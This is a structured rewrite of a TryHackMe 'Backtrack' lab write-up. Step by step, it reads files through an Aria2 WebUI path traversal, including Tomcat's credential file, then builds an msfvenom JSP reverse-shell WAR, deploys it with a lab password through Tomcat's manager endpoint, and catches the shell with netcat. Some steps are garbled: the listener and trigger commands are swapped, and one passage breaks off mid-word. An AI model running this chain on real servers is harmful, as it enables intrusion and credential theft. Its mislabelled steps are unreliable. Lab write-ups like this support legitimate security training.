# Backtrack - TryHackMe writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F18FB6BF67FF9366`
> Repository: Esther7171/TryHackMe-Walkthroughs
> Original path: Room/Backtrack/readme.md
> Source: https://github.com/Esther7171/TryHackMe-Walkthroughs/blob/138c0c2c34de41237df1170ed20b355e15193173/Room/Backtrack/readme.md
> License: BSD
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

I started with a standard nmap scan to enumerate services and versions on the target. 22/tcp - OpenSSH 8.2p1 (standard SSH) 8080/tcp - Apache Tomcat 8.5.93 (default Tomcat web page) 8888/tcp - HTTP service responding with an Aria2 WebUI page (nmap's fingerprint shows Aria2 WebUI)

## Concept

I focused on the web UI on port 8888. After inspecting the web interface I recognized it as Aria2 WebUI, which has a known path traversal vulnerability tracked as CVE-2023–39141. I tested a simple proof-of-concept path-traversal request using curl (exact command I ran): The curl request returned the contents of /etc/passwd. This confirms the Aria2 WebUI instance is vulnerable to a directory traversal (path-traversal) allowing access to files outside the webroot.

## Objective

Reproduce the documented solution for Backtrack - TryHackMe writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Reconnaissance
- Vulnerability Reasearch
- Finding Tomcat credentials
- Generating a reverse shell WAR

## Tools

nmap, curl, netcat, python, strings, file

## Phases

### recon: Initial Reconnaissance

I started with a standard nmap scan to enumerate services and versions on the target. 22/tcp - OpenSSH 8.2p1 (standard SSH) 8080/tcp - Apache Tomcat 8.5.93 (default Tomcat web page) 8888/tcp - HTTP service responding with an Aria2 WebUI page (nmap's fingerprint shows Aria2 WebUI)

```bash
nmap -sV -sC {target_ip}
```

**Expected:** PORT     STATE SERVICE         VERSION
22/tcp   open  ssh             OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 55:41:5a:65:e3:d8:c2:4f:59:a1:68:b6:79:8a:e3:fb (RSA)
|   256 79:8a:12:64:cc:5c:d2:b7:38:dd:4f:07:76:4f:92:e2 (ECDSA)
|_  256 ce:e2:28:01:5f:0f:6a:77:df:1e:0a:79:df:9a:54:47 (ED25519)
8080/tcp open  http            Apache Tomcat 8.5.93
|_http-title: Apache Tomcat/8.5.93
|_http-favicon: Apache Tomcat
8888/tcp open  sun-answerbook?
| fingerprint-strings: 
|   GetRequest, HTTPOptions: 
|     HTTP/1.1 200 OK
|     Content-Type: text/html
|     Date: Sun, 09 Nov 2025 14:11:57 GMT
|     Connection: close
|     
|     
|     
|     
|     
|     
|     
|_    <svg aria-hidden="true" style="position: absolute; width: 0; height: 0; overflow: hidden;" version="1.1" xm

### analysis: Vulnerability Reasearch

I focused on the web UI on port 8888. After inspecting the web interface I recognized it as Aria2 WebUI, which has a known path traversal vulnerability tracked as CVE-2023–39141. I tested a simple proof-of-concept path-traversal request using curl (exact command I ran): The curl request returned the contents of /etc/passwd. This confirms the Aria2 WebUI instance is vulnerable to a directory traversal (path-traversal) allowing access to files outside the webroot.

```bash
curl --path-as-is http://backtrack.thm:8888/../../../../../../../../../../../../../../../../../../../../etc/passwd
```

**Expected:** returned the contents of /etc/passwd.

### analysis: Finding Tomcat credentials

Using the file‑traversal vulnerability discovered earlier, I read files outside the webroot to locate Tomcat's user configuration. Tomcat user accounts are typically stored in /opt/tomcat/conf/tomcat-users.xml, so I attempted to read that file with the exact command shown below. username=tomcat password=<REDACTED_SECRET> I attempted to access the Tomcat Manager GUI with these credentials but received an HTTP 403 because the tomcat user lacked the manager-gui role. Even though the GUI was block

```bash
curl --path-as-is http://backtrack.thm:8888/../../../../../../../../../../../../../../../../../../../../opt/tomcat/conf/tomcat-users.xml
```

**Expected:** shown below.

### exploitation: Generating a reverse shell WAR

I built a Java/JSP reverse shell packaged as a WAR using msfvenom. The exact command I used was:

Documented artifact:
msfvenom -p java/jsp_shell_reverse_tcp LHOST= LPORT=4444 -f war -o exploit.war

### exploitation: Uploading the WAR (bypassing the 403)

To bypass the GUI restriction, I uploaded the WAR directly to Tomcat's text manager endpoint using basic authentication. This is the exact curl command I ran to deploy the WAR to the /foo context:

```bash
curl -v -u tomcat:OPx52k53D8OkTZpx4fr --upload-file exploit.war "http://backtrack.thm:8080/manager/text/deploy?path=/foo&update=true"
```

### exploitation: Triggering the shell and catching the callback

I started a local listener and then triggered the deployed web application to execute the JSP reverse shell. Start the listener (exact command):

```bash
curl http://backtrack.thm:8080/foo/
```

**Expected:** rlwrap nc -lnvp 4444

### exploitation: Stabilising the shell

I upgraded the shell to a proper interactive TTY and set the terminal type using the following commands (exact): After upgrading the shell, I captured the first flag.

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
# Press Ctrl+Z to background the session locally
# Then run on your machine:
stty raw -echo; fg
```

### flag_recovery: Captured Flag1.txt

who am i

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `Esther7171/TryHackMe-Walkthroughs`
- Path: `Room/Backtrack/readme.md`
- Commit: `138c0c2c34de41237df1170ed20b355e15193173`
- URL: https://github.com/Esther7171/TryHackMe-Walkthroughs/blob/138c0c2c34de41237df1170ed20b355e15193173/Room/Backtrack/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
